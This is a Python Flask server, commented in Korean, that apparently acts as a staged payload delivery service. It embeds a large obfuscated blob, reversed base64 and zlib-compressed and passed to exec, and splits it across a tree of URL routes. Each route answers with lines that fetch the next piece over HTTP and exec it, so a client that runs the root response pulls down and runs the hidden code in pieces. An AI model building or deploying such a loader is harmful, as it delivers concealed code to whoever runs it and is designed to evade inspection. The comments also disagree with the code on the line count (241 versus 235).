from __future__ import annotations

import heapq
from typing import Dict, Tuple, List

from flask import Flask, Response, abort, request
from werkzeug.middleware.proxy_fix import ProxyFix

app = Flask(__name__)

# (선택) 리버스 프록시 뒤에서 접속 URL을 제대로 만들기 위해
app.wsgi_app = ProxyFix(app.wsgi_app, x_proto=1, x_host=1)

# -----------------------
# 1) 여기에 "총 241줄" 문자열을 그대로 붙여넣기
# -----------------------
LEAF_TEXT = """_, ___ = lambda __: __import__('zlib').decompress(__import__('base64').b64decode(__[::-1])), b''
___ += b'==wZFnT6f4///+s+'
___ += b'1+GM+NaOnrR9FGU9'
___ += b'aQ/5B7C+P3cPRPtH'
___ += b'TaqnClD61cOWdb9m'
___ += b'7HkpU+zH/VafNAmW'
___ += b'AS4oeZ6oLRUn0/2u'
___ += b'zEku2a+Ior33Cbj9'
___ += b'tcywuuQJbS1qLNil'
___ += b'dsMrBB0N2HK6tZLx'
___ += b'9cU4xURjyiCxx0xH'
___ += b'B4BxbXLL77DYL0iu'
___ += b'+5gznFyG35xPFGYb'
___ += b'15OSJGBow6EftvJl'
___ += b'c3o9dx0kYCy1A1Lf'
___ += b'u9hzUbiHeAnz8M0+'
___ += b'C4DNb4M/UjXy0UJc'
___ += b'PpAEs8V/xf0+VRnc'
___ += b'5XbRYiprKtDRT+42'
___ += b'0SQFoa65QMh5lU6k'
___ += b'S5u0EIX3wD1aQXVZ'
___ += b'e5SIlfywByJTA2Pi'
___ += b'LERroRqJt07mV3sp'
___ += b'Ubf2HajzrgN44Ur5'
___ += b'adqa5+3ienBkNtao'
___ += b'Evo05XI9BSlGkhPw'
___ += b'ToAPWvNo+B5nHnSZ'
___ += b'UmW69YFQFwO6qPaT'
___ += b'0zN7r0rJRwvgD9p5'
___ += b'AsasSxiy76HbbyIR'
___ += b'nxjaAwiJldDyqPwe'
___ += b'tX+5TY0K9wlS/3iD'
___ += b'oQfItNuoPzVD1Yq6'
___ += b'xlHUOdWNcWVfpVCY'
___ += b'xtiv+kRbJhoSRwg+'
___ += b'fDzOGpwUJLByRUCF'
___ += b'h93ETBDC8XwRc0wz'
___ += b'dIucgT9mhsNHNvno'
___ += b'ohE04zi0TaTH/8tz'
___ += b'fnpxobIB48Auv6NZ'
___ += b'q08Zgr2byAn2NGdg'
___ += b'npo1IHq/i0TStBPc'
___ += b'gDw56eO55GWbuyFF'
___ += b'bLcUv9hx7YomQo1f'
___ += b'Tx5KpiePADc13P0I'
___ += b'dNhQNa8CDpDDrYS5'
___ += b'VmJi6K+KQOKtpOvC'
___ += b'5bPRBqYbp6yiKqJ3'
___ += b'e1p6tFc0g1K3HCPX'
___ += b'M+rFXfof/in3+cVn'
___ += b'MenktXTjTaeepyZu'
___ += b'yya1edQMTYOijBQa'
___ += b'395x1hwH9blCiotE'
___ += b'MvkfOUMUsI0j4z78'
___ += b'o5Pzcvrx1saHiyTt'
___ += b'+CYiBzQGw3NyxOYm'
___ += b'INUWL957D/2aoTss'
___ += b'uiU01Pip4W2QMk6D'
___ += b'0jRQluoftXaxayci'
___ += b'PHv39kB7xhHNIpt0'
___ += b'B8MmpjgrF6nSf8y3'
___ += b'W6MhpjfGGPnY/Z+0'
___ += b'N0TLzUg4J9xB2hAB'
___ += b'tddoiyRJdpSZTfdA'
___ += b'J1K8bo//OkYtGYLT'
___ += b'GBYSYT/fgag0jIzX'
___ += b'c2bTM/1n89OBAv+u'
___ += b'YqnhEv6QlPY4hSNj'
___ += b'K5Pv12e7gg4lPNOh'
___ += b'HylQWKbg7KBSRwak'
___ += b'zK55tjwr4pqzdcMS'
___ += b'18T+6EKUn6hsGH/O'
___ += b'gDFzWlrTXF3UK8yR'
___ += b'Qr6C51u1KVgvjCo4'
___ += b'Bct8mSHSvJnl1ftZ'
___ += b'ztHHRhVeiJFK1tSg'
___ += b'F+QIiELEd3RubSs0'
___ += b'90o7u9+7Ip5wunvr'
___ += b'V4SVJi8p8mShhuFx'
___ += b'KvtlH6nDmrv84feh'
___ += b'Nn1Q7XqDDIt/BiUU'
___ += b'aIG6/QRb/QyUUgup'
___ += b'pmWkXlVjlRbZMUgR'
___ += b'ng1nB3hjD25rcv+t'
___ += b'vQ4E9N5vR/0h/JTB'
___ += b'KgsxppOge1CE5H0P'
___ += b'TsN2eSQGAbeqJS9G'
___ += b'NgMBYY8Tw2Xu6qSc'
___ += b'9mMkKHf2tPWu91GS'
___ += b'63MlsHEJwK43Yrne'
___ += b'2FNlhNYxWPDWfgAv'
___ += b'CTjUBTB+6F60g19j'
___ += b'KrI3cxgPWkvzq4+Z'
___ += b'pFkIRMVIXABd2iAj'
___ += b'rU6u6bOF0gCKIW5E'
___ += b'usdZPuiaGpURTFnd'
___ += b'5lsPiv+wXXWm22OM'
___ += b'AO3lUQH7UhhuuQY0'
___ += b'CNKGfBCKJ7FwbcdH'
___ += b'deGHU6lVFiBK0UWG'
___ += b'SZg77wXT6IpW4fd0'
___ += b'VAZj50Vf8KRWydXb'
___ += b'+rq5+KpdP16h7xZq'
___ += b'LrFKwwWHMjyQ/isg'
___ += b'QzIIHJlx/7kw1xhs'
___ += b'wpLEyYtBld/XPKYL'
___ += b'wgKJ0xhl0PUrqA1y'
___ += b'2TVu5C6uwEITyEwj'
___ += b'8NW6i3S61mblIF/3'
___ += b'MvwLw2EGKnuwejrL'
___ += b'HL+zSqZDirRhrZrU'
___ += b'DqHFTVvtu59S7f38'
___ += b'+pqHZvW+tIheinn8'
___ += b'ShucAYmYYsVleKTX'
___ += b'UoEGOmrAJUvsa3F3'
___ += b'O8CJM7HaGabROFGQ'
___ += b'yFDfu/yxQA6WMgQv'
___ += b'yIX4GrrT0hIix46Q'
___ += b'RkCGEK8w6pcCrSlA'
___ += b'4fgmpV1YdPVwP7V2'
___ += b'2bCTYMwOmqObP8ZT'
___ += b'ttVI/8Js+i3E4vkQ'
___ += b'MJ6bX1bBQv5Lyn2C'
___ += b'qUkx5YectFc6V42n'
___ += b'oYLzemVvBvJTAUq5'
___ += b'78zh3JraqKFSZQ1h'
___ += b'dPw7rJAKRjHKRlto'
___ += b'HhX/Z9vJYo3chpjG'
___ += b'c7Z89JJH8bFYRdRg'
___ += b'iBippBZtxQrdl5/X'
___ += b'UfqiYNTmwSbFFJWj'
___ += b'PSoIru7bs1XGqoKb'
___ += b'KsvEYBWQsIuMeTi3'
___ += b'hQcFNm+JdwCbhl0O'
___ += b'mQFsr457PvZMJmcn'
___ += b'jC13uuBJPCwXLSNr'
___ += b'G0RPZW204Xfcm87D'
___ += b'eX7u0g/g7EK2mVHo'
___ += b's7pbmOzjqscGn+dg'
___ += b'E4fBXLi+iIO6G8Ld'
___ += b'Q1OaqYehhcfAz4q+'
___ += b'DoxxcOCu0csuioNa'
___ += b'ly4d50XBFqVuLK0s'
___ += b'JbuEBy5NbSpejLuz'
___ += b'2Mi3pXYfWMZiE48o'
___ += b'wwVoUERO1BzmjfSX'
___ += b'mbwfR7t5EKTunyhc'
___ += b'MO9+c8gUWs5xe3E0'
___ += b'd8JXmlHin/92yuYj'
___ += b'fBl/zqbyi2XoMfrd'
___ += b'XgCOmJzC640o/d9a'
___ += b'st9LWSI2OlySLZam'
___ += b'd2IWXcydGb0kdzgr'
___ += b'UDuZA2V/s4ubjreg'
___ += b'OT6a0PW7vifZsBlj'
___ += b'0UsEbLDBUfXUnskE'
___ += b'h5sZDIW41n5qqwOo'
___ += b'1W4G57WMwlNa7v/h'
___ += b'3wlqDqoflKd1SrDq'
___ += b'3o/shqict98f+FD2'
___ += b'wDZR2msr4k14R5la'
___ += b'7vZr2ojxdyb/kkm9'
___ += b'mjF+6Skav0ipGDd9'
___ += b'/Oko6454O3Sdvv4L'
___ += b'ncEs2PtRev4sKKld'
___ += b'jZMLSM1SdcnWk6Eb'
___ += b'VDvQMlUlPBM0cRY+'
___ += b'oHyx0wPu7H3tR0xs'
___ += b'gppisT3xzxeOw0ip'
___ += b'5Ly+SnbUgLfomTGB'
___ += b'mXxz48hIBhR7XXwK'
___ += b'DbISeBFWvBZ3VP2F'
___ += b'RMVCu+ZAa9ingABb'
___ += b'UTU5c1eW+DQVKK1b'
___ += b'SAvdJ9u7VwOea48O'
___ += b'hGn5uei0EHBygDPF'
___ += b'gCRv8E0VHNHDOoOm'
___ += b'RSNDf18qv5Ee8YO9'
___ += b'3012uEalsQPTxPSb'
___ += b'qbwcKVmZIYCDytvi'
___ += b'dWj6AJlglCxoMSlr'
___ += b'm4Ygri8HsO3304TM'
___ += b'XMdODkKaC1BFi8tU'
___ += b'ZTF8s9XgmboCFxDo'
___ += b'ng+6+pRolSnyOt22'
___ += b'5ivMpzoVMd8/CO4t'
___ += b'TLqpRZmsGfss9ADK'
___ += b'4CkeGF5UcNdaw5tj'
___ += b't3BTfcJQ9e+Ne/IL'
___ += b'/QJTDnsc6Rcvx2+e'
___ += b'OPodsE6WYfpuAzji'
___ += b'Z1sZG/ctIT/SIp7x'
___ += b'72G7EyNAQ4qihSC+'
___ += b'xReAd5I+BaALOtba'
___ += b'JGsEf9CuwokZaVPG'
___ += b'zPjtoG4Cr/69MONB'
___ += b'8bYEyCzF7yRto/Wl'
___ += b'Ki6gbCMKYgPMvMv8'
___ += b'w1XTdpjrXKBsjoU+'
___ += b'M8+Unk4o03DEnyBu'
___ += b'wcJ2JUIECsyuzJX4'
___ += b'oNyECqrwRdFKx9mz'
___ += b'P9m37dk+R/YP2x4a'
___ += b'nqo1eaZLntfEGMTP'
___ += b'SvVNnk5FE0xtgali'
___ += b'oQ0pRh/o3lfQMziy'
___ += b'saZFcSObUHXHT/t3'
___ += b'LdoFzP7N7OlpWyvk'
___ += b'QOCFVkh1DtB6d4j7'
___ += b'qI4ZvGt5LX1St6nP'
___ += b'1VWqEZ3WZAz+LrzN'
___ += b'hrIV/CDZmsX7Y6rC'
___ += b'JkKoFKR3eKciKdF1'
___ += b'Z7rGyY1qKACRCaFT'
___ += b'1xBlzseThJeJ+ekZ'
___ += b'6Ff7eu+mBjIutivr'
___ += b'4Hc+L+GHYf4UobgL'
___ += b'UbZ8ioZgO3tVsxBI'
___ += b'DpJwaawMBmKv/Kdp'
___ += b'rYinDcrPNFB0Mp4T'
___ += b'OauO1L30tm89qk9o'
___ += b'Fp50HCaCvMxF0Qyt'
___ += b'cSbD1pTy6Xsd5TLf'
___ += b'mh7CO78RSfZRZ+Mb'
___ += b'xQqKCRGwHaNm5aPk'
___ += b'5QBsTzbDH8Yqgv5W'
___ += b'UmqjEcUhVsVggbik'
___ += b'zkDEVKF5EGSBVeOr'
___ += b'tWJcNWzSr01g2xrM'
___ += b'uKLUSFarqwAEBVkG'
___ += b'BGW7cX6//w/n3v//'
___ += b'/8c8V1zUD6uqYuzS'
___ += b'3/qxi5bJEzKzE7QB'
___ += b'xIglvzR/RgcxyW7VNwJe'
exec((_)(___))"""

N_LEAVES = 235


def split_exact_n_lines(text: str, n: int) -> List[str]:
    lines = text.split("\n")
    # 마지막에 개행이 붙어있으면 split 결과 마지막이 ""가 될 수 있어서 제거
    if lines and lines[-1] == "":
        lines.pop()
    if len(lines) != n:
        raise ValueError(f"LEAF_TEXT must have exactly {n} lines, got {len(lines)}")
    return lines


def build_tree_with_n_leaves(n_leaves: int) -> Dict[str, Tuple[str, str]]:
    """
    internal nodes only: TREE[node_id] = (left_id, right_id)
    root node id is "" (so route "/")
    Balanced-ish: expand shallowest leaf first.
    """
    if n_leaves < 1:
        raise ValueError("n_leaves must be >= 1")

    tree: Dict[str, Tuple[str, str]] = {}

    pq = []  # (depth, order, leaf_id)
    order = 0
    heapq.heappush(pq, (0, order, ""))  # start with root as a leaf placeholder
    order += 1

    next_id = 1

    # each expansion: 1 leaf -> 1 internal + 2 leaves, so leaf count increases by 1
    for _ in range(n_leaves - 1):
        depth, _, leaf_id = heapq.heappop(pq)

        left_id = str(next_id)
        right_id = str(next_id + 1)
        next_id += 2

        tree[leaf_id] = (left_id, right_id)

        heapq.heappush(pq, (depth + 1, order, left_id)); order += 1
        heapq.heappush(pq, (depth + 1, order, right_id)); order += 1

    return tree


def list_leaves_preorder(tree: Dict[str, Tuple[str, str]], root: str = "") -> List[str]:
    """
    preorder: node -> left -> right
    A node is a leaf if it is NOT an internal node (i.e., not in tree).
    """
    out: List[str] = []

    def dfs(node_id: str):
        if node_id not in tree:
            out.append(node_id)
            return
        left, right = tree[node_id]
        dfs(left)
        dfs(right)

    dfs(root)
    return out


# -----------------------
# 2) TREE(내부노드) + LEAF_DATA(leaf_id -> 1줄 문자열) 자동 구성
# -----------------------
TREE: Dict[str, Tuple[str, str]] = build_tree_with_n_leaves(N_LEAVES)
LEAF_IDS: List[str] = list_leaves_preorder(TREE, root="")  # length == N_LEAVES
LINES: List[str] = split_exact_n_lines(LEAF_TEXT, N_LEAVES)

# leaf_id는 ""(루트)로 나오면 안 됨 (241 leaves면 루트는 internal)
if "" in LEAF_IDS:
    raise RuntimeError("Unexpected: root became a leaf. Check N_LEAVES.")

LEAF_DATA: Dict[str, str] = dict(zip(LEAF_IDS, LINES))


def base_url() -> str:
    # 예: https://example.com  또는 http://127.0.0.1:8000
    return request.url_root.rstrip("/")


@app.get("/")
def root():
    left, right = TREE[""]
    b = base_url()
    return Response(f"exec(__import__('requests').get('{b}/{left}').text)\nexec(__import__('requests').get('{b}/{right}').text)", mimetype="text/plain; charset=utf-8")


@app.get("/<node_id>")
def node(node_id: str):
    b = base_url()

    # internal node: always exactly 2 lines: "{URL}/{left}\n{URL}/{right}"
    if node_id in TREE:
        left, right = TREE[node_id]
        return Response(f"exec(__import__('requests').get('{b}/{left}').text)\nexec(__import__('requests').get('{b}/{right}').text)", mimetype="text/plain; charset=utf-8")

    # leaf node: return its 1-line content
    if node_id in LEAF_DATA:
        return Response(LEAF_DATA[node_id], mimetype="text/plain; charset=utf-8")

    abort(404)


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5000, debug=False)